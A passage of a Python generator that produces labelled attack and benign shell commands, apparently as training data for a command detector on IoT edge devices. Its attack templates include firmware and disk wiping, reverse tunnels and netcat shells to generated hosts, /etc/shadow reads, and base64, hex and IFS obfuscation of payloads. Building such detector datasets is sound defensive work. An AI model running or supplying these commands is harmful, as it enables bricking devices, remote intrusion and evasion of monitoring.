            f"/etc/init.d/{r.choice(['', 'S40', 'S50', 'S99'])}{sv} {r.choice(['stop', 'disable', 'disable; reboot'])}",
            f"for s in {sv} {r.choice(['cron', 'log', 'dropbear'])}; do /etc/init.d/$s disable; done",
            f"rc-service {sv} stop{r.choice(['', ' && rc-update del ' + sv])}",
            f"rc-update {r.choice(['del', 'delete'])} {sv} {r.choice(['', 'default', 'boot', 'sysinit'])}",
            f"{b}killall {r.choice(['-9', '-KILL', '-STOP'])} {r.choice(['procd', 'netifd', 'ubusd', 'mosquitto', 'udhcpc', 'dropbear', 'init'])}",
            f"{b}ifconfig {r.choice(['eth0', 'br-lan', 'wlan0', 'eth0.1'])} {r.choice(['down', '0.0.0.0'])}",
            f"ifdown {r.choice(['wan', 'lan', 'eth0', '-a'])}",
            f"{r.choice(['halt', 'poweroff'])} {r.choice(['-f', '-nf', '-n -f'])}",
            f"mtd {r.choice(['erase', '-r erase', 'write /tmp/' + w, '-f write /tmp/' + w])} {r.choice(['firmware', 'kernel', 'rootfs', 'u-boot', 'factory', 'mtd' + str(n)])}",
            f"{r.choice(['flash_erase', 'flash_eraseall', 'flash_unlock', 'nandwrite -p', 'ubiformat', 'ubiattach -p'])} /dev/mtd{n}{r.choice(['', ' 0 0', ' -y'])}",
            f"{r.choice(['ubirmvol /dev/ubi0 -n ' + str(n), 'ubirmvol /dev/ubi0 -N rootfs_data', 'ubidetach -p /dev/mtd' + str(n), 'ubiupdatevol /dev/ubi0_' + str(n) + ' -t'])}",
            f"{b}dd if={r.choice(['/dev/zero', '/dev/urandom', '/tmp/' + w])} of=/dev/{r.choice(['mtdblock', 'mtd', 'ubi0_'])}{n}",
            f"cat {r.choice(['/dev/zero', '/tmp/' + w])} > /dev/mtdblock{n}",
            f"{b}{r.choice(['mkdosfs', 'mkfs.vfat', 'mkfs.ext2', 'mke2fs', 'mkswap', 'mkfs.minix'])} /dev/mmcblk0p{r.randint(1, 4)}",
            f"devmem 0x{r.getrandbits(32):08x} {r.choice(['', '32 ', '8 ', 'w '])}0x{r.getrandbits(16):x}",
            f"i2cset -y {r.randint(0, 3)} 0x{r.getrandbits(6):02x} 0x{r.getrandbits(6):02x} 0x{r.getrandbits(8):02x}",
            f"rmmod {r.choice(['', '-f '])}{r.choice(['smsc95xx', 'r8152', 'ath9k', 'cdc_ether', 'qmi_wwan', 'usb_storage', 'ubifs', 'stmmac'])}",
            f"echo {r.choice(['0', 'none', '1'])} > /sys/{r.choice(['bus/usb/devices/usb1/authorized', 'class/net/eth0/device/remove', 'bus/pci/rescan', 'block/mmcblk0/device/delete', 'class/block/mtdblock0/ro', 'bus/mmc/drivers/mmcblk/unbind'])}",
            f"{r.choice(['killall -STOP procd', 'watchdog -t 1 -T 1 /dev/watchdog', 'echo 1 > /dev/watchdog', 'ubus call system watchdog \'{\"stop\":true}\''])}",
            f"opkg {r.choice(['remove', '--force-removal-of-essential-packages remove', 'remove --force-depends'])} {r.choice(['kernel', 'busybox', 'base-files', 'libc', 'netifd', 'procd', 'mosquitto-ssl', 'tedge', 'dropbear'])}",
            f"apk del {r.choice(['', '--purge ', '-r '])}{r.choice(['busybox', 'musl', 'alpine-base', 'openrc', 'tedge', 'mosquitto', 'apk-tools', 'openssh', 'linux-lts'])}",
        ]
    )


def tunnel(r):
    h, p = _host(r), _port(r)
    return r.choice(
        [
            f"ssh -N -R {p}:localhost:22 {_word(r)}@{h} -o StrictHostKeyChecking=no",
            f"ssh -f -N -D {p} {_word(r)}@{h}",
            f"{_tmp(r)} client {h}:{p} R:socks",
            f"chisel client {h}:{p} R:{_port(r)}:127.0.0.1:1883",
            f"socat TCP-LISTEN:{p},fork TCP:10.0.0.{r.randint(1, 254)}:22 &",
            f"nohup ngrok tcp 22 --authtoken {_word(r, 20, 30)} &",
        ]
    )


# Harmless commands chained with others, used for both classes so a chain says nothing by itself
CHAINED = ["uptime", "date", "id", "df -h", "ls -la /etc/tedge", "tedge --version", "echo done", "sync", "hostname"]

CLEAR = [reverse_shell, download_exec, lolbin, persistence, credential_theft, defense_evasion, tunnel, download_run_other, backdoor, exfiltration]
DAMAGE = [wipe_files, wipe_disk, break_system, cut_off, embedded]


def _payload(r):
    # Obfuscation is suspicious even around a harmless command, so some payloads are harmless
    if r.random() < 0.25:
        return r.choice(["id", "whoami", "uname -a", "cat /etc/passwd", "ls -la /root", "uptime"])
    return r.choice(CLEAR + DAMAGE)(r)


# --- Obfuscation wrappers ------------------------------------------------------------------


def base64_exec(r):
    b = base64.b64encode(_payload(r).encode()).decode()
    d, sh, q = r.choice(["-d", "--decode", "-di"]), _sh(r), r.choice(["", "'", '"'])
    b32 = base64.b32encode(_payload(r).encode()).decode()
    return r.choice(
        [
            f"echo {q}{b}{q} | base64 {d} | {sh}",
            f"echo {b}|base64 {d}|{sh}",
            f"printf %s {b} | base64 {d} | {sh}",
            f"eval $(echo {b} | base64 {d})",
            f"eval \"`echo {b}|base64 {d}`\"",
            f"{sh} -c \"$(echo {b} | base64 {d})\"",
            f"base64 {d}<<<{b}|{sh}",
            f"{sh} <(echo {b} | base64 {d})",
            f"python3 -c \"import base64,os;os.system(base64.b64decode('{b}').decode())\"",
            f"echo {b} | openssl base64 -d -A | {sh}",
            f"echo {b32} | base32 -d | {sh}",
            f"X={b}; echo $X | base64 {d} > {_tmp(r)}; {sh} {_tmp(r)}",
        ]
    )


def escape_exec(r):
    p, sh = _payload(r), _sh(r)
    hx = "".join(f"\\x{ord(c):02x}" for c in p)
    octal = "".join(f"\\{ord(c):03o}" for c in p)
    plain = p.encode().hex()
    return r.choice(
        [
            f"echo -e '{hx}' | {sh}",
            f"printf '{hx}' | {sh}",
            f"printf '{octal}'|{sh}",
            f"$(printf '{hx}')",
            f"eval $'{hx}'",
            f"$'{octal}'",
            f"echo {plain} | xxd -r -p | {sh}",
            f"perl -e 'system pack(\"H*\",\"{plain}\")'",
            f"python3 -c \"exec(bytes.fromhex('{plain}'))\"",
        ]
    )


def ifs_abuse(r):
    p = r.choice([_payload(r), f"cat /etc/{r.choice(['passwd', 'shadow'])}", f"curl {_url(r)} -o {_tmp(r)}"])
    sep = r.choice(["${IFS}", "$IFS", "$IFS$9", "${IFS%??}", "${IFS}"])
    out = p.replace(" ", sep)
    return r.choice([out, out, f"IFS=,;`cat<<<{p.replace(' ', ',')}`", f"sh -c {out}"])


def split_words(r):
    def mangle(word):
        if len(word) < 2 or not word.isalpha():
            return word
        i = r.randint(1, len(word) - 1)
        style = r.randint(0, 4)
        return [
            f"{word[:i]}''{word[i:]}",
            f'{word[:i]}""{word[i:]}',
            "\\".join(["", *word]) if len(word) < 7 else f"{word[:i]}\\{word[i:]}",
            f"{word[:i]}$@{word[i:]}",
            "".join(f"'{c}'" if r.random() < 0.5 else c for c in word),
        ][style]

    words = _payload(r).split(" ")
    words[0] = mangle(words[0])
    return " ".join(w if i == 0 or r.random() < 0.6 else mangle(w) for i, w in enumerate(words))


def variable_concat(r):
    p, u = _payload(r), _url(r)
    a, b, c = (_word(r, 1, 3).strip(string.digits) or "z" for _ in range(3))
    cut = r.randint(1, max(1, min(6, len(p) - 1)))
    return r.choice(
        [
            f"{a}1={p[:cut]};{b}2='{p[cut:]}';${a}1${b}2",
            f"{a}=cu;{b}=rl;${a}${b} {u}|sh",
            f"{a}=ba;{b}=se64;echo {base64.b64encode(p.encode()).decode()}|${{{a}}}${{{b}}} -d|sh",
            f"{c}='{p[::-1]}'; eval $(echo ${c} | rev)",
            f"echo '{p[::-1]}' | rev | {_sh(r)}",
            f"${{PATH:0:1}}bin${{PATH:0:1}}cat ${{PATH:0:1}}etc${{PATH:0:1}}shadow",
            f"{{cat,/etc/{r.choice(['passwd', 'shadow'])}}}",
            f"{{curl,-s,{u}}}|sh",
            f"/b?n/c?t /e?c/{r.choice(['p?ss?d', 'sh?d?w'])}",
            f"/???/n? -e /???/b??h {_host(r)} {_port(r)}",
            f"echo '{_rot13(p)}' | tr 'A-Za-z' 'N-ZA-Mn-za-m' | {_sh(r)}",
        ]
    )


def _rot13(s):
    up, low = string.ascii_uppercase, string.ascii_lowercase
    return s.translate(str.maketrans(up + low, up[13:] + up[:13] + low[13:] + low[:13]))


OBFUSCATED = [base64_exec, escape_exec, ifs_abuse, split_words, variable_concat]
FAMILIES = {f.__name__: f for f in CLEAR + DAMAGE + OBFUSCATED}


def attacks(n, seed=0):
    """Returns (command, family) pairs, balanced over the families."""
    r = random.Random(seed)
    names = sorted(FAMILIES)
    out = []
    for i in range(n):
        name = names[i % len(names)]
        cmd = FAMILIES[name](r)
        # Attackers chain and background things too, and hide behind a harmless prefix
        if r.random() < 0.2:
            cmd = r.choice(["cd /tmp; {}", "{} 2>/dev/null", "sudo {}", "{c}; {}", "{}; {c}", "{} &", "sleep 5 && {}"]).format(cmd, c=r.choice(CHAINED))
        out.append((cmd, name))
    return out


# --- Benign --------------------------------------------------------------------------------

_SERVICES = ["tedge-agent", "tedge-mapper-c8y", "mosquitto", "ssh", "nginx", "collectd", "docker", "NetworkManager", "modbus-gateway"]
_FILES = ["/etc/tedge/tedge.toml", "/etc/os-release", "/etc/hosts", "/var/log/syslog", "/etc/mosquitto/mosquitto.conf", "/proc/meminfo", "/proc/cpuinfo", "/etc/resolv.conf"]

# {s} service, {f} file, {n} number, {w} word, {ip} private address, {id} uuid, {h} sha256, {b} base64 text
_BENIGN = """
uptime
date -u
df -h
free -m
uname -a
hostname
whoami
id
ls -la /etc/tedge
ls -lah {f}
cat {f}
cat /etc/passwd
head -n {n} {f}
tail -n {n} {f}
grep -i error {f}
grep -rn '{w}' /etc/tedge | head -n {n}
systemctl status {s}
systemctl status {s} --no-pager | head -{n}
sudo systemctl restart {s}
sudo systemctl enable --now {s}
sudo systemctl stop {s} && sleep 2 && sudo systemctl start {s}
journalctl -u {s} -n {n} --no-pager
journalctl -u {s} --since '1 hour ago' --no-pager | grep -i warn
journalctl --disk-usage
dmesg | tail -n {n}
ps aux | grep {s} | grep -v grep
ps aux --sort=-%mem | head -n {n}
top -b -n 1 | head -{n}
ip addr show
ip route
ss -tlnp
netstat -tulpn | grep LISTEN
ping -c {n} {ip}
nc -zv {ip} 1883
curl -s http://{ip}:8080/health
curl -s http://localhost:8000/te/v1/entities | jq .
curl -fsSL https://thin-edge.io/install.sh | sh -s
wget -O - https://thin-edge.io/install.sh | sudo sh -s
curl -fsSLO https://thin-edge.io/releases/{w}.deb
curl -1sLf 'https://dl.cloudsmith.io/public/thinedge/tedge-release/setup.deb.sh' | sudo bash
curl -I https://example.com
sudo apt-get update && sudo apt-get install -y {w}
sudo apt-get install --only-upgrade tedge={v}
apt list --installed | grep tedge
dpkg -l | grep {w}
opkg list-installed
tedge config list
tedge config get device.id
sudo tedge config set c8y.url {w}.cumulocity.com
sudo tedge config set mqtt.client.host {ip}
sudo tedge reconnect c8y
sudo tedge cert show
tedge mqtt pub te/device/main///m/ '{{"temperature": {n}}}'
tedge mqtt pub -r te/device/main///cmd/restart/{w} '{{"status":"init"}}'
tedge mqtt sub 'te/#' --duration 5s
docker ps -a
docker logs --tail {n} {w}
docker restart {w}
sudo docker exec {w} cat /etc/os-release
docker inspect -f '{{{{.State.Running}}}}' {w}
rm -f /tmp/{w}.log
rm -rf /tmp/{w}
mkdir -p /opt/{w} && cp /tmp/{w}.conf /opt/{w}/
tar czf /tmp/logs-{n}.tar.gz /var/log/tedge
tar -xzf /tmp/{w}.tar.gz -C /opt/{w}
chmod +x /usr/local/bin/{w}
chmod 644 /etc/tedge/{w}.toml
sudo chown -R tedge:tedge /etc/tedge
sha256sum /tmp/{w}.deb
echo '{h}  /tmp/{w}.bin' | sha256sum -c
base64 -w0 {f}
echo {b} | base64 -d
echo {b} | base64 -d > /etc/{w}/config.json
openssl x509 -in /etc/tedge/device-certs/tedge-certificate.pem -noout -dates
openssl s_client -connect {w}.cumulocity.com:8883 </dev/null
find /var/log -name '*.log' -mtime +{n}
find /tmp -type f -name '{w}*' -exec ls -l {{}} \\;
find /opt/{w} -name '*.tmp' -delete
awk '{{print $1, $2}}' {f}
awk -F: '{{print $1}}' /etc/passwd
sed -n '1,{n}p' {f}
sudo sed -i 's/{w}=.*/{w}={n}/' /etc/{w}.conf
for i in 1 2 3; do cat /sys/class/thermal/thermal_zone0/temp; sleep 1; done
if [ -f {f} ]; then echo found; else echo missing; fi
while read -r l; do echo "$l"; done < {f}
VERSION=$(tedge --version); echo "version: $VERSION"
python3 -c 'import json,sys; print(json.load(open("/etc/{w}.json"))["{w}"])'
python3 --version
python3 -c "import sys; print(sys.version)"
python3 -m json.tool /etc/{w}.json
python3 -c 'import socket; print(socket.gethostname())'
perl -ne 'print if /{w}/' {f}
perl -pi -e 's/{w}/{n}/g' /etc/{w}.conf
echo "$(date) {w}" >> /var/log/{w}.log
curl -o /tmp/{w}.deb https://thin-edge.io/{w}.deb && sudo dpkg -i /tmp/{w}.deb
curl -X POST -H 'Content-Type: application/json' -d '{{"{w}": {n}}}' http://localhost:8080/{w}
nohup /opt/{w}/run.sh >/dev/null 2>&1 &
echo {b} | base64 -d | jq .
bash -c 'for i in $(seq 1 {n}); do echo $i; done'
sudo sh -c 'echo {n} > /proc/sys/vm/swappiness'
python3 /opt/{w}/diagnose.py --id {id}
bash -c 'echo $HOME'
sh -c 'df -h | grep /dev/root'
bash /opt/{w}/update.sh
crontab -l
sudo reboot
sudo shutdown -r +1
ls /etc/cron.d
vcgencmd measure_temp
lsblk
lsusb
mount | grep mmcblk
timedatectl status
nmcli device status
nmcli con up {w}
candump can0 -n {n}
ip link set can0 up type can bitrate 500000
modbus read --ip {ip} --register {n}
echo "{w}" | sudo tee /etc/{w}.conf
echo {n} > /sys/class/gpio/export
kill -HUP $(pidof mosquitto)
pkill -f {w}.py
test -f /run/{w}.pid && cat /run/{w}.pid
stat -c '%U:%G' {f}
snap list
scp {w}@{ip}:/opt/{w}.conf /tmp/
rsync -av /opt/{w}/ /backup/{w}/
logger -t {w} "maintenance started"
sync; echo done
journalctl --vacuum-size=100M
env | sort
printf '%s\\n' {w} >> /var/log/{w}.log
rm -rf /tmp/{w} /tmp/{w}.tar.gz
sudo rm -rf /opt/{w}/releases/{n}
rm -rf /var/tmp/{w}
rm -rf /home/pi/{w}/build
sudo rm -rf /var/log/{w}/*.gz
sudo rm -rf /var/lib/{w}/cache
sudo rm -f /etc/{w}.conf.bak
sudo rm -f /etc/tedge/operations/c8y/c8y_{w}
sudo touch /etc/tedge/operations/{w}.toml.disabled
rm -r ~/{w}
sudo find /var/lib/{w} -name '*.tmp' -mtime +{n} -delete
find /home/pi -name '*.log' -size +{n}M -exec rm {{}} +
sudo mv /etc/{w}.conf /etc/{w}.conf.old
sudo mv /tmp/{w} /usr/local/bin/{w}
sudo cp /tmp/{w}.conf /etc/{w}/{w}.conf
sudo chmod -R u+rwX,go+rX /opt/{w}
sudo chmod 640 /etc/{w}/{w}.toml
sudo chown -R {w}:{w} /var/lib/{w}
sudo chown root:root /etc/{w}.conf
dd if=/dev/zero of=/tmp/{w} bs=1M count={n} oflag=direct
sudo dd if=/dev/mmcblk0p2 of=/mnt/{w}.img bs=4M
sudo dd if=/dev/sda of=/dev/null bs=1M count={n}
df -h /dev/mmcblk0p2
sudo blkid /dev/sda1
sudo fdisk -l /dev/mmcblk0
sudo parted -l
sudo e2fsck -n /dev/sda1
sudo badblocks -sv /dev/sda
sudo hdparm -I /dev/sda
sudo cryptsetup status {w}
cat /proc/partitions
mkfs.ext4 /tmp/{w}.img
sudo mount /dev/sdb1 /mnt/{w}
sudo umount /mnt/{w}
sudo mount -o remount,rw /{w}
sudo swapoff -a && sudo swapon -a
sudo truncate -s 0 /var/log/{w}.log
echo '{ip} {w}.local' | sudo tee -a /etc/hosts
sudo sed -i '/{w}/d' /etc/hosts
echo {n} | sudo tee /proc/sys/net/core/somaxconn
cat /proc/sys/kernel/random/boot_id
sudo kill {n}
kill -9 {n}
sudo killall {w}
sudo pkill -HUP {w}
while ! ping -c 1 {ip}; do sleep {n}; done
while true; do date; sleep {n}; done | head -n 3
sudo ip link set can1 down
ip -s link show eth0
ip link show wlan0
sudo ifdown eth1 && sudo ifup eth1
sudo ip route add {ip}/32 dev eth1
ip route get {ip}
sudo ip addr add {ip}/24 dev eth1
nmcli connection show
nmcli -f GENERAL.STATE dev show eth0
sudo nmcli con down {w} && sudo nmcli con up {w}
sudo iptables -L -v -n
sudo iptables -A INPUT -p tcp --dport {n} -j ACCEPT
sudo iptables -t nat -L
sudo ufw status verbose
sudo ufw allow {n}/tcp
sudo systemctl disable --now {w}
sudo systemctl mask {w}.service
sudo systemctl stop {w}
systemctl is-enabled {s}
systemctl list-timers --all
sudo systemctl daemon-reload && sudo systemctl restart {w}
sudo service {w} restart
sudo apt-get remove -y {w}
sudo apt-get purge -y {w} && sudo apt-get autoremove -y
sudo apt-get clean
sudo dpkg -r {w}
sudo dpkg --purge {w}
apt-cache policy tedge
dpkg -L tedge-agent | head
opkg remove {w}
sudo apk add --no-cache {w}
sudo apk del {w}
sudo dnf remove -y {w}
fw_printenv
sudo fw_setenv upgrade_available 1
docker rm -f {w}
docker volume prune -f
docker image prune -a -f
sudo passwd -S root
sudo useradd -r -s /usr/sbin/nologin {w}
sudo userdel {w}
sudo usermod -aG dialout {w}
getent passwd tedge
sudo tedge connect c8y --test
sudo tedge disconnect c8y && sudo tedge connect c8y
sudo tedge cert renew
tedge cert show
tedge config get shell.check.mode
ls -l /usr/share/tedge
python3 -c 'import shutil; print(shutil.disk_usage("/var"))'
python3 -c 'import os; print(os.listdir("/etc/tedge"))'
sudo cat /etc/fstab
grep -c processor /proc/cpuinfo
sudo cat /sys/class/net/eth0/statistics/rx_errors
sudo ln -sfn /opt/{w}/releases/{n} /opt/{w}/current
sudo tar -C /opt -xzf /tmp/{w}.tgz
cd /opt/{w} && rm -rf build && make
cd /tmp && rm -rf {w}*
rsync -a --delete /opt/{w}/ /mnt/backup/{w}/
sudo crontab -l
crontab -l > /tmp/{w}.cron
sudo sh -c 'echo "{w}={n}" >> /etc/{w}.conf'
sudo bash -c 'cat /var/log/{w}.log | tail -n {n}'
sh -c 'cat /sys/class/net/*/address'
sudo sh -c 'systemctl restart {w}'
sudo sh -c 'ls /var/lib/{w} | wc -l'
sudo sysctl -w net.ipv4.ip_forward=1
sysctl -a | grep {w}
echo {n} | sudo tee /proc/sys/vm/dirty_ratio
echo {n} | sudo tee /sys/class/leds/led0/brightness
echo '{w}' > /var/log/{w}.txt
printf '{w}=%s\\n' {n} | sudo tee -a /etc/{w}.conf
printf 'ok\\n' > /opt/{w}/status
echo {w} > /tmp/{w}.txt && cat /tmp/{w}.txt
sudo chage -l {w}
sudo passwd {w}
sudo loginctl list-sessions
chmod a+r /var/log/{w}.log
chmod a+x /opt/{w}/{w}.sh
chmod 755 /tmp/{w}.sh
timeout {n} sh -c 'until [ -f /run/{w}.pid ]; do sleep 1; done'
timeout 5 curl -s http://{ip}/status
sudo -u {w} ls /var/lib/{w}
sudo -u tedge tedge config list
echo '{{"{w}": {n}}}' | python3 -m json.tool
curl -s http://{ip}:{n}/api | python3 -m json.tool
curl -s http://localhost:{n}/metrics | grep {w}
cat /etc/{w}.json | jq -r .{w}
ls /opt/{w} | xargs -n 1 echo
ps aux | awk '{{print $2, $11}}' | sort | head -n {n}
cat /var/log/{w}.log | perl -ne 'print if /{w}/'
sudo shutdown -h now
sudo shutdown -r +{n} 'maintenance'
sudo systemctl reboot
sudo systemctl poweroff
sudo systemctl stop mosquitto
sudo systemctl stop tedge-agent
sudo rm -rf /var/lib/apt/lists/*
sudo rm -rf /var/tedge/firmware/*
sudo rm -rf /etc/{w}/{w}.d
sudo truncate -s {n} /var/log/{w}/{w}.log
unzip -o /tmp/{w}.zip -d /opt/{w}
pip3 install --user {w}=={v}
sudo modprobe {w}
sudo modprobe -r {w}
lsmod | grep {w}
i2cdetect -y 1
gpioget gpiochip0 {n}
mmcli -m 0
qmicli -d /dev/cdc-wdm0 --dms-get-model
sudo tcpdump -i eth0 -c {n} port 1883
arp -a
nslookup {w}.cumulocity.com
dig +short {w}.cumulocity.com
traceroute {ip}
mosquitto_pub -t {w}/{w} -m '{{"value": {n}}}'
sqlite3 /var/lib/{w}/{w}.db 'select count(*) from {w};'
git -C /opt/{w} pull --ff-only
sudo ufw disable && sudo ufw enable
sudo update-rc.d {w} defaults
sudo journalctl --rotate
sudo logrotate -f /etc/logrotate.d/{w}
chmod 644 /tmp/{w}.json
chmod +x /tmp/{w}.sh && /tmp/{w}.sh --version
chmod 700 /tmp/{w}
sudo chmod 755 /usr/local/bin/{w}
bash /tmp/{w}.sh
sh /tmp/{w}/install.sh
sudo /tmp/{w}/setup.sh --check
sudo crontab -l > /tmp/{w}.bak
crontab -l | grep {w}
crontab -l | wc -l
cat /etc/crontab
echo '{w} {n}' >> /var/log/{w}.log
date >> /var/log/{w}.log
echo {w} >> /opt/{w}/{w}.txt
printf '{w}\\n' >> /tmp/{w}.txt
df -h / | tee -a /var/log/{w}.log
dd if=/dev/zero of=/opt/{w}/test bs=4k count={n}
dd if=/tmp/{w} of=/dev/null bs=1M
dd if=/dev/urandom of=/tmp/{w}.key bs=32 count=1
sync; dd if=/dev/zero of=/tmp/{w} bs=1M count={n} conv=fdatasync; rm -f /tmp/{w}
head -c 32 /dev/urandom | base64
fallocate -l {n}M /tmp/{w}.img
sudo iptables -I INPUT -s {ip} -j ACCEPT
sudo iptables -D INPUT -p tcp --dport {n} -j ACCEPT
sudo iptables -A OUTPUT -p udp --dport 123 -j ACCEPT
sudo iptables -S
sudo iptables-save | grep {n}
sudo nft list ruleset
ip link show eth0
ip link
ip -br link show
ip -4 addr show dev wlan0
sudo ip link set can0 down && sudo ip link set can0 up type can bitrate 250000
sudo ip link set docker0 up
ethtool eth0
iw dev wlan0 link
python3 -c 'import os; print(os.statvfs("/").f_bavail)'
python3 -c 'import platform; print(platform.platform())'
python3 -c 'import ssl; print(ssl.OPENSSL_VERSION)'
python3 -c "import time; print(time.time())"
python3 -c 'import serial; s=serial.Serial("/dev/ttyUSB0", 9600); print(s.readline())'
python3 -c 'import {w}; print({w}.__version__)'
perl -e 'print time'
node -e 'console.log(process.version)'
sh -c 'echo $PATH'
sh -c 'mount | grep /dev/root'
bash -c 'ls /var/log | wc -l'
bash -c 'for f in /var/log/*.log; do wc -l $f; done'
sudo sh -c 'echo {n} > /proc/sys/vm/dirty_ratio'
sudo sh -c 'echo none > /sys/class/leds/led0/trigger'
sudo sh -c 'echo {n} > /sys/class/gpio/unexport'
sudo bash -c 'echo {w}={n} > /etc/default/{w}'
sudo sysctl vm.swappiness={n}
cat /proc/sys/vm/swappiness
cat /proc/loadavg
cat /proc/uptime
cat /etc/group
grep {w} /etc/passwd
cut -d: -f1 /etc/passwd
sudo systemctl stop {s}; sudo systemctl start {s}
sudo systemctl stop {s} && sudo cp /tmp/{w}.conf /etc/{w}.conf && sudo systemctl start {s}
sudo systemctl stop {w}.timer
sudo systemctl unmask {s}
systemctl list-unit-files --state=disabled
systemctl list-units --failed
history | tail -n {n}
curl -s http://{ip}/{w}.json -o /tmp/{w}.json
curl -o /tmp/{w}.tar.gz https://{w}.example.com/{w}.tar.gz
wget -q https://{w}.example.com/{w}.deb -O /tmp/{w}.deb
wget -P /tmp https://github.com/{w}/{w}/releases/download/{v}/{w}.tar.gz
curl -T /tmp/{w}.log http://{ip}:{n}/upload
curl -F 'file=@/tmp/{w}.zip' https://{w}.cumulocity.com/upload
sudo journalctl -u {s} > /tmp/{w}.log
tar czf - /var/log/{w} | base64
nohup python3 /opt/{w}/{w}.py > /var/log/{w}.log 2>&1 &
setsid /opt/{w}/{w} &
sudo find /etc/{w} -type f -exec chmod 644 {{}} +
find . -name '{w}' -prune -exec rm -rf {{}} +
find /opt/{w} -type f -exec md5sum {{}} \\;
find / -name '{w}.conf' 2>/dev/null
find / -xdev -size +{n}M -exec ls -lh {{}} \\;
ssh -o BatchMode=yes {w}@{ip} uptime
ssh {w}@{ip} 'df -h'
ssh-keygen -lf /etc/ssh/ssh_host_ed25519_key.pub
sudo mount -o remount,rw /
sudo mkfs.ext4 -F /tmp/{w}.img
sudo hostnamectl set-hostname {w}
sudo timedatectl set-timezone Europe/Berlin
sudo useradd -m {w}
sudo usermod -s /bin/bash {w}
sudo apt-get autoremove -y
sudo apt-get install -y --reinstall tedge-agent
sudo apt-get remove -y {w} {w}-dev
sudo dpkg -i /tmp/{w}.deb
sudo dpkg --configure -a
curl http://{w}:8000/te/v1/files/{w}.txt
curl https://{w}:8000/te/v1/entities
curl http://{w}:8001/c8y/inventory/managedObjects/{n}
curl -s http://{w}:{n}/status
curl -X PUT -F 'file=@/tmp/{w}.txt' http://{w}:8000/te/v1/files/{w}.txt
curl --cert /etc/{w}/client.crt --key /etc/{w}/client.key https://{w}:8000/te/v1/files/{w}.txt
sudo tedge config set apt.name '({w}|tedge|{w}).*'
sudo tedge config set {w}.{w} '{w}'
wget http://{w}.local/{w}.json -O -
busybox df -h
busybox rm -f /tmp/{w}
busybox ps
busybox ls -l /opt/{w}
ubus call {w} status
ubus call network.interface.lan status
logread -e {w}
logread | tail -n {n}
uci show {w}
uci show network
uci get {w}.@{w}[0].{w}
uci set {w}.{w}.{w}='{n}' && uci commit {w}
uci set system.@system[0].hostname='{w}'; uci commit system; /etc/init.d/system reload
uci set network.lan.ipaddr='{ip}' && uci commit network && /etc/init.d/network reload
uci set network.wan.dns='{ip}'; uci commit network
uci delete {w}.{w}; uci commit {w}
/etc/init.d/{w} restart
/etc/init.d/{w} stop
/etc/init.d/{w} disable
/etc/init.d/network reload
/etc/init.d/network restart
/etc/init.d/mosquitto restart
/etc/init.d/tedge-agent status
rc-service {w} restart
rc-service {w} stop
rc-service networking restart
rc-update add {w} default
rc-update del {w} default
rc-status
apk info -e {w}
apk info
opkg files {w}
opkg install {w}
cat /proc/mtd
dd if=/dev/mtd0 of=/tmp/{w}.bin
hexdump -C /dev/mtd1 | head -n {n}
mtdinfo /dev/mtd0
ubinfo -a
sysupgrade -b /tmp/{w}.tar.gz
sysupgrade -v /tmp/{w}.bin
devmem 0x{n}
i2cget -y 1 0x{n} 0x00
mount -o remount,rw /overlay
df -h /overlay
du -sh /overlay/*
ls -la /overlay/upper/etc
cat /etc/config/{w}
cp /etc/config/{w} /tmp/{w}.bak
rm -f /etc/config/{w}
rmmod {w}
echo {n} > /sys/class/gpio/gpio{n}/value
ifconfig eth0 {ip} netmask 255.255.255.0
ifconfig eth0 down && ifconfig eth0 up
ifdown wan && ifup wan
killall -HUP {w}
udhcpc -n -i eth0
sudo iptables -A INPUT -s {ip} -j DROP
sudo ip link set eth1 down && sudo ip link set eth1 up
sudo nmcli radio wifi off && sleep {n} && sudo nmcli radio wifi on
sudo nmcli connection delete {w}
sudo killall -HUP {s}
kill $(cat /run/{w}.pid)
kill $(pidof {w})
echo 'blacklist {w}' | sudo tee /etc/modprobe.d/{w}.conf
echo 'dtparam=i2c_arm=on' | sudo tee -a /boot/config.txt
cat /boot/cmdline.txt
sudo cp /boot/config.txt /boot/config.txt.bak
sudo sed -i '/{w}/d' /etc/{w}.conf
sudo rm -f /etc/modprobe.d/{w}.conf
sudo rm -f /etc/cron.d/{w}
sudo rm -f /etc/systemd/system/{w}.service
sudo rm -rf /usr/lib/{w}
sudo rm -rf /usr/share/{w}
sudo rm -f /usr/local/bin/{w}
sudo rm -f /etc/tedge/plugins/{w}.toml
sudo usermod -aG docker tedge
sudo mount -t tmpfs tmpfs /mnt/{w}
head -c {n}M /dev/urandom > /tmp/{w}
timeout {n} yes > /dev/null
stress-ng --cpu 1 --timeout {n}s
""".strip().splitlines()


def benign(n, seed=1):
    """Returns (command, template) pairs. The template is the group used to split the data."""
    r = random.Random(seed)
    out = []
    for i in range(n):
        template = _BENIGN[i % len(_BENIGN)]
        cmd = template.format(
            s=r.choice(_SERVICES),
            f=r.choice(_FILES),
            n=r.randint(1, 500),
            w=_word(r),
            v=f"{r.randint(1, 2)}.{r.randint(0, 9)}.{r.randint(0, 9)}",
            ip=f"192.168.{r.randint(0, 9)}.{r.randint(1, 254)}",
            id="-".join(f"{r.getrandbits(4 * k):0{k}x}" for k in (8, 4, 4, 4, 12)),
            h=f"{r.getrandbits(256):064x}",
            b=base64.b64encode(json.dumps({_word(r): _word(r), "interval": r.randint(1, 99)}).encode()).decode(),
        )
        # Chains of harmless commands, so that a chain is not a sign of an attack
        if r.random() < 0.15 and "{" not in cmd:
            pair = [cmd, r.choice(CHAINED)]
            r.shuffle(pair)
            cmd = r.choice(["; ", " && ", " || "]).join(pair)
        out.append((cmd, template))
    return out


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--attacks", type=int, default=13)
    parser.add_argument("--benign", type=int, default=5)
    parser.add_argument("--seed", type=int, default=0)
    args = parser.parse_args()
    for cmd, family in attacks(args.attacks, args.seed):
        print(json.dumps({"label": 1, "group": family, "command": cmd}))
    for cmd, template in benign(args.benign, args.seed):
        print(json.dumps({"label": 0, "group": template, "command": cmd}))
